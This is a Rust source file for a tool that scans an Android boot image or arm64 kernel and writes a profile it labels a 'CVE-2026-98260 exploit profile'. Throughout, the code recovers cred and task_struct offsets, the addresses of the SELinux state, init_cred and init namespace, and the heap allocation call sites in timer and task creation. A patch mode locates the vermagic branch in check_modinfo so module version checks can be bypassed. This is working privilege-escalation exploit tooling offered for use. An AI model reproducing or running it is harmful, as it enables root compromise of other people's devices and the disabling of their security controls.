//! Emit a CVE-2026-98260 `timer` profile from an Android boot image or raw
//! arm64 Image.
//!
//! Everything is recovered offline from the image itself:
//!   * BTF -> task_struct / cred / k_itimer layout
//!   * embedded kallsyms -> logical symbol addresses
//!   * `do_timer_create` / `dup_task_struct` BL scan -> kmem allocation sites
//!
//! Usage: stellar-extract <boot.img|Image> [--out profile.conf]

use std::path::PathBuf;

use stellar_extract::boot::BootImage;
use stellar_extract::btf::Btf;
use stellar_extract::error::{ExtractError, Result};
use stellar_extract::kallsyms::{find_data_symbol, find_function, unique, Kallsyms};
use stellar_extract::kallsyms_finder;
use stellar_extract::layout;

fn main() {
    if let Err(err) = run() {
        eprintln!("error: {err}");
        std::process::exit(1);
    }
}

fn run() -> Result<()> {
    let mut args = std::env::args().skip(1);
    let image_path = args
        .next()
        .map(PathBuf::from)
        .ok_or_else(|| ExtractError::new(
            "usage: stellar-extract <boot.img|Image> [--patch] [--no-btf] [--out file]",
        ))?;
    let mut out_path: Option<PathBuf> = None;
    let mut patch_mode = false;
    let mut force_no_btf = false;
    while let Some(arg) = args.next() {
        match arg.as_str() {
            "--patch" => patch_mode = true,
            "--no-btf" => force_no_btf = true,
            "--out" | "-o" => {
                out_path = Some(PathBuf::from(
                    args.next()
                        .ok_or_else(|| ExtractError::new("--out needs a path"))?,
                ));
            }
            other => {
                return Err(ExtractError::new(format!(
                    "unknown argument {other:?}; usage: stellar-extract <boot.img|Image> [--patch] [--no-btf] [--out file]"
                )));
            }
        }
    }

    let boot = BootImage::load(&image_path)?;
    let release = boot
        .release()
        .ok_or_else(|| ExtractError::new("kernel release string not found in image"))?;
    // BTF is optional.  The image is a complete, authoritative source of the
    // struct layout through kallsyms + AArch64 instruction patterns.
    let btf_info = boot.embedded_btf_at();

    let ks = kallsyms_finder::recover(
        &boot.kernel,
        btf_info
            .as_ref()
            .map(|(offset, blob)| (*offset, blob.len())),
    )?;
    eprintln!("info: kallsyms symbols={}", ks.symbols.len());

    let base = unique(&ks.symbols, "_text")
        .or_else(|| unique(&ks.symbols, "_head"))
        .ok_or_else(|| ExtractError::new("kallsyms has no unique _text/_head"))?;

    if patch_mode {
        emit_patch_offsets(&boot.kernel, &ks, base, &release)?;
        return Ok(());
    }

    let (layout, btf_size, source) = match btf_info {
        Some((btf_offset, btf_blob)) if !force_no_btf => {
            let btf = Btf::new(&btf_blob)?;
            eprintln!(
                "info: release={release} btf_offset={btf_offset:#x} btf_size={:#x}",
                btf_blob.len()
            );
            (layout::from_btf(&btf)?, btf_blob.len(), "stellar-extract")
        }
        other => {
            if let Some((offset, blob)) = other.as_ref() {
                eprintln!(
                    "info: ignoring BTF at {offset:#x} (size {:#x}); --no-btf",
                    blob.len()
                );
            } else {
                eprintln!("info: no embedded BTF; deriving layout from disassembly");
            }
            (
                layout::from_disassembly(&boot.kernel, base, &ks)?,
                0usize,
                "stellar-extract-disasm",
            )
        }
    };
    eprintln!(
        "info: layout task_cred={:#x} task_seccomp={:#x} cred_size={:#x} \
         cred_user={:#x} cred_group_info={:#x} ucounts={} kitimer={:#x}/{:#x}",
        layout.task_cred,
        layout.task_seccomp,
        layout.cred_size,
        layout.cred_user,
        layout.cred_group_info,
        layout
            .cred_ucounts
            .map(|value| format!("{value:#x}"))
            .unwrap_or_else(|| "none".into()),
        layout.kitimer_size,
        layout.kitimer_cpu_node,
    );

    let selinux_state = data_symbol(&ks, "selinux_state")
        .ok_or_else(|| ExtractError::new("kallsyms symbol selinux_state not found"))?;
    let init_cred = data_symbol(&ks, "init_cred");
    let init_user_ns = data_symbol(&ks, "init_user_ns")
        .or_else(|| init_cred_field(&boot.kernel, base, init_cred, layout.cred_user_ns))
        .ok_or_else(|| ExtractError::new("kallsyms symbol init_user_ns not found"))?;
    let init_ucounts = data_symbol(&ks, "init_ucounts").or_else(|| {
        if layout.has_ucounts() {
            init_cred_field(
                &boot.kernel,
                base,
                init_cred,
                layout.cred_ucounts.unwrap_or(0),
            )
        } else {
            None
        }
    });
    let init_groups = data_symbol(&ks, "init_groups")
        .or_else(|| init_cred_field(&boot.kernel, base, init_cred, layout.cred_group_info))
        .ok_or_else(|| ExtractError::new("kallsyms symbol init_groups not found"))?;

    let do_timer_create = func_symbol(&ks, "do_timer_create")
        .ok_or_else(|| ExtractError::new("kallsyms symbol do_timer_create not found"))?;
    let dup_task_struct = func_symbol(&ks, "dup_task_struct")
        .ok_or_else(|| ExtractError::new("kallsyms symbol dup_task_struct not found"))?;
    let kmem_cache_alloc = func_symbol(&ks, "kmem_cache_alloc")
        .or_else(|| func_symbol(&ks, "__kmem_cache_alloc_node"))
        .ok_or_else(|| ExtractError::new("kallsyms symbol kmem_cache_alloc not found"))?;
    eprintln!(
        "info: base={base:#x} kmem_cache_alloc={kmem_cache_alloc:#x} \
         do_timer_create={do_timer_create:#x} dup_task_struct={dup_task_struct:#x}"
    );

    let image_end = base.saturating_add(boot.kernel.len() as u64);
    let timer_site = find_alloc_site(
        &boot.kernel,
        &ks,
        base,
        image_end,
        do_timer_create,
        kmem_cache_alloc,
    )
    .ok_or_else(|| {
        ExtractError::new("no kmem_cache_alloc call found in do_timer_create")
    })?;
    let task_site = find_alloc_site(
        &boot.kernel,
        &ks,
        base,
        image_end,
        dup_task_struct,
        kmem_cache_alloc,
    )
    .or_else(|| scan_task_site(&boot.kernel, base, kmem_cache_alloc))
    .ok_or_else(|| {
        ExtractError::new("no kmem_cache_alloc call found in dup_task_struct")
    })?;
    eprintln!(
        "info: timer_alloc_site={timer_site:#x} low21={:#x}",
        timer_site & 0x1f_ffff
    );
    eprintln!(
        "info: task_alloc_site={task_site:#x} low21={:#x}",
        task_site & 0x1f_ffff
    );

    let mut out = String::new();
    out.push_str("# PD2254 CVE-2026-98260 exploit profile\n");
    out.push_str("# generated by stellar-extract from the boot image\n");
    line_str(&mut out, "release", &release);
    line_num(&mut out, "schema", 2);
    line_hex(&mut out, "kimage_text_base", base);
    line_hex(&mut out, "btf_size", btf_size as u64);
    line_num(&mut out, "task_cred", layout.task_cred as u64);
    line_num(&mut out, "task_real_cred", layout.task_real_cred as u64);
    line_num(&mut out, "task_seccomp", layout.task_seccomp as u64);
    line_num(&mut out, "task_comm", layout.task_comm as u64);
    line_num(&mut out, "cred_size", layout.cred_size as u64);
    line_num(&mut out, "cred_uid", layout.cred_uid as u64);
    line_num(&mut out, "cred_gid", layout.cred_gid as u64);
    line_num(&mut out, "cred_suid", layout.cred_suid as u64);
    line_num(&mut out, "cred_sgid", layout.cred_sgid as u64);
    line_num(&mut out, "cred_euid", layout.cred_euid as u64);
    line_num(&mut out, "cred_egid", layout.cred_egid as u64);
    line_num(&mut out, "cred_fsuid", layout.cred_fsuid as u64);
    line_num(&mut out, "cred_fsgid", layout.cred_fsgid as u64);
    line_num(&mut out, "cred_securebits", layout.cred_securebits as u64);
    line_num(
        &mut out,
        "cred_cap_inheritable",
        layout.cred_cap_inheritable as u64,
    );
    line_num(
        &mut out,
        "cred_cap_permitted",
        layout.cred_cap_permitted as u64,
    );
    line_num(
        &mut out,
        "cred_cap_effective",
        layout.cred_cap_effective as u64,
    );
    line_num(&mut out, "cred_cap_bset", layout.cred_cap_bset as u64);
    line_num(
        &mut out,
        "cred_cap_ambient",
        layout.cred_cap_ambient as u64,
    );
    line_num(&mut out, "cred_security", layout.cred_security as u64);
    line_num(&mut out, "cred_user", layout.cred_user as u64);
    line_num(&mut out, "cred_user_ns", layout.cred_user_ns as u64);
    if let Some(ucounts) = layout.cred_ucounts {
        line_num(&mut out, "cred_ucounts", ucounts as u64);
    }
    line_num(&mut out, "cred_group_info", layout.cred_group_info as u64);
    line_num(
        &mut out,
        "cred_has_ucounts",
        u8::from(layout.has_ucounts()) as u64,
    );
    line_num(&mut out, "kitimer_size", layout.kitimer_size as u64);
    line_num(
        &mut out,
        "kitimer_cpu_node",
        layout.kitimer_cpu_node as u64,
    );
    line_hex(&mut out, "off_selinux_enforcing", selinux_state - base);
    line_hex(&mut out, "off_init_user_ns", init_user_ns - base);
    if let Some(init_ucounts) = init_ucounts {
        line_hex(&mut out, "off_init_ucounts", init_ucounts - base);
    }
    line_hex(&mut out, "off_init_groups", init_groups - base);
    line_hex(&mut out, "timer_alloc_site", base + timer_site);
    line_hex(&mut out, "timer_alloc_low21", timer_site & 0x1f_ffff);
    line_hex(&mut out, "task_alloc_site", base + task_site);
    line_hex(&mut out, "task_alloc_low21", task_site & 0x1f_ffff);
    line_num(&mut out, "task_alloc_bytes", layout.task_alloc_bytes as u64);
    if let Some(cred_req) = layout.cred_req {
        line_num(&mut out, "cred_req", cred_req as u64);
    }
    if let Some(cred_alloc) = layout.cred_alloc {
        line_num(&mut out, "cred_alloc", cred_alloc as u64);
    }
    line_str(&mut out, "sites", "profile");
    line_str(&mut out, "source", source);

    if let Some(path) = out_path {
        std::fs::write(&path, out)?;
        eprintln!("info: wrote {}", path.display());
    } else {
        print!("{out}");
    }
    Ok(())
}

fn emit_patch_offsets(
    image: &[u8],
    ks: &Kallsyms,
    base: u64,
    release: &str,
) -> Result<()> {
    println!("patch_release = \"{release}\"");

    let cm = func_symbol(ks, "check_modinfo");
    let strcmp = func_symbol(ks, "strcmp");
    let mut found: Option<(u64, u64, u32)> = None;

    if let (Some(cm), Some(strcmp)) = (cm, strcmp) {
        let image_end = base.saturating_add(image.len() as u64);
        let end = next_symbol(ks, cm, image_end);
        let start = cm.checked_sub(base).unwrap_or(0) as usize;
        let mut end_off = end.checked_sub(base).unwrap_or(0) as usize;
        end_off = end_off
            .min(start.saturating_add(0x2000))
            .min(image.len());

        let mut pc = start & !3;
        while pc + 8 <= end_off {
            let insn = u32::from_le_bytes(image[pc..pc + 4].try_into().unwrap());
            if (insn >> 26) == 0x25 {
                let imm = (insn & 0x03ff_ffff) as i32;
                let imm = if imm & 0x0200_0000 != 0 {
                    imm - 0x0400_0000
                } else {
                    imm
                };
                let target = (base + pc as u64).wrapping_add_signed((imm as i64) * 4);
                if target == strcmp {
                    let next = u32::from_le_bytes(image[pc + 4..pc + 8].try_into().unwrap());
                    if (next & 0xff00_001f) == 0x3500_0000 {
                        let imm19 = ((next >> 5) & 0x7ffff) as i32;
                        let simm = if imm19 & 0x40000 != 0 {
                            imm19 - 0x80000
                        } else {
                            imm19
                        };
                        let cbnz_target = (base + (pc + 4) as u64)
                            .wrapping_add_signed((simm as i64) * 4);
                        if cbnz_target > base + (pc as u64 + 4)
                            && cbnz_target < base + end_off as u64
                        {
                            found = Some((start as u64, pc as u64, next));
                            break;
                        }
                    }
                }
            }
            pc += 4;
        }
    }

    match found {
        Some((func_start, pc, insn)) => {
            println!("patch_supported = 1");
            println!("patch_check_modinfo_symbol = {:#x}", base + func_start);
            println!("patch_check_modinfo_bl_off = {:#x}", pc - func_start);
            println!("patch_check_modinfo_off = {:#x}", pc + 4 - func_start);
            println!("patch_check_modinfo_insn = {:#x}", insn);
            eprintln!(
                "info: check_modinfo={:#x} vermagic_cbnz=+{:#x} insn={:#x}",
                base + func_start,
                pc + 4 - func_start,
                insn
            );
        }
        None => {
            println!("patch_supported = 0");
            eprintln!("info: check_modinfo vermagic pattern not found");
        }
    }

    if let Some(vm) = data_symbol(ks, "vermagic") {
        if let Some(off) = vm.checked_sub(base) {
            let off = off as usize;
            if off < image.len() {
                let len = image[off..]
                    .iter()
                    .position(|&b| b == 0)
                    .unwrap_or(0)
                    .min(256);
                if len > 0 {
                    let value = String::from_utf8_lossy(&image[off..off + len]);
                    println!("patch_vermagic = \"{value}\"");
                }
            }
        }
    }
    Ok(())
}

fn data_symbol(ks: &Kallsyms, name: &str) -> Option<u64> {
    find_data_symbol(&ks.symbols, &ks.types, name, &[name]).or_else(|| unique(&ks.symbols, name))
}

fn func_symbol(ks: &Kallsyms, name: &str) -> Option<u64> {
    find_function(&ks.symbols, name, &[name]).or_else(|| unique(&ks.symbols, name))
}

/// Read a u64 from the image at an unslid kernel virtual address.
fn read_u64(image: &[u8], base: u64, addr: u64) -> Option<u64> {
    let off = addr.checked_sub(base)? as usize;
    let bytes = image.get(off..off.checked_add(8)?)?;
    Some(u64::from_le_bytes(bytes.try_into().ok()?))
}

/// Fallback for data symbols omitted from kallsyms: the field lives in the
/// static `init_cred` image, so its value is an absolute pointer we can read.
fn init_cred_field(
    image: &[u8],
    base: u64,
    init_cred: Option<u64>,
    field_offset: u32,
) -> Option<u64> {
    let value = read_u64(image, base, init_cred?.checked_add(field_offset as u64)?)?;
    if value >> 48 == 0xffff {
        Some(value)
    } else {
        None
    }
}

fn line_str(out: &mut String, key: &str, value: &str) {
    out.push_str(&format!("{key} = \"{value}\"\n"));
}

fn line_num(out: &mut String, key: &str, value: u64) {
    out.push_str(&format!("{key} = {value}\n"));
}

fn line_hex(out: &mut String, key: &str, value: u64) {
    out.push_str(&format!("{key} = {value:#x}\n"));
}

/// First symbol address strictly after `after`, used as the function end.
fn next_symbol(ks: &Kallsyms, after: u64, limit: u64) -> u64 {
    let mut end = limit;
    for values in ks.symbols.values() {
        for &value in values {
            if value > after && value < end {
                end = value;
            }
        }
    }
    end
}

fn find_alloc_site(
    image: &[u8],
    ks: &Kallsyms,
    base: u64,
    image_end: u64,
    function: u64,
    target: u64,
) -> Option<u64> {
    let end = next_symbol(ks, function, image_end);
    let start_off = (function.checked_sub(base)?) as usize;
    let mut end_off = (end.checked_sub(base)?) as usize;
    end_off = end_off.min(start_off.saturating_add(0x4000));
    bl_sites(image, base, start_off, end_off, target)
        .into_iter()
        .next()
}

fn bl_sites(image: &[u8], base: u64, start: usize, end: usize, target: u64) -> Vec<u64> {
    let mut hits = Vec::new();
    if start >= end || end > image.len() {
        return hits;
    }
    let mut pc = start & !3;
    while pc + 4 <= end {
        let insn = u32::from_le_bytes(image[pc..pc + 4].try_into().unwrap());
        if (insn >> 26) == 0x25 {
            let imm = (insn & 0x03ff_ffff) as i32;
            let imm = if imm & 0x0200_0000 != 0 {
                imm - 0x0400_0000
            } else {
                imm
            };
            let addr = (base + pc as u64).wrapping_add_signed((imm as i64) * 4);
            if addr == target {
                hits.push(pc as u64 + 4);
            }
        }
        pc += 4;
    }
    hits
}

/// Fallback for builds where dup_task_struct is partially inlined: find
/// `mov w1, #0xcc0` followed by `bl kmem_cache_alloc`.
fn scan_task_site(image: &[u8], base: u64, target: u64) -> Option<u64> {
    const MOV_W1_CC0: u32 = 0x5281_9801;
    let pattern = MOV_W1_CC0.to_le_bytes();
    let mut pc = 0usize;
    while pc + 12 <= image.len() {
        if image[pc..pc + 4] == pattern {
            let insn = u32::from_le_bytes(image[pc + 8..pc + 12].try_into().unwrap());
            if (insn >> 26) == 0x25 {
                let imm = (insn & 0x03ff_ffff) as i32;
                let imm = if imm & 0x0200_0000 != 0 {
                    imm - 0x0400_0000
                } else {
                    imm
                };
                let addr = (base + (pc + 8) as u64).wrapping_add_signed((imm as i64) * 4);
                if addr == target {
                    return Some(pc as u64 + 12);
                }
            }
        }
        pc += 4;
    }
    None
}
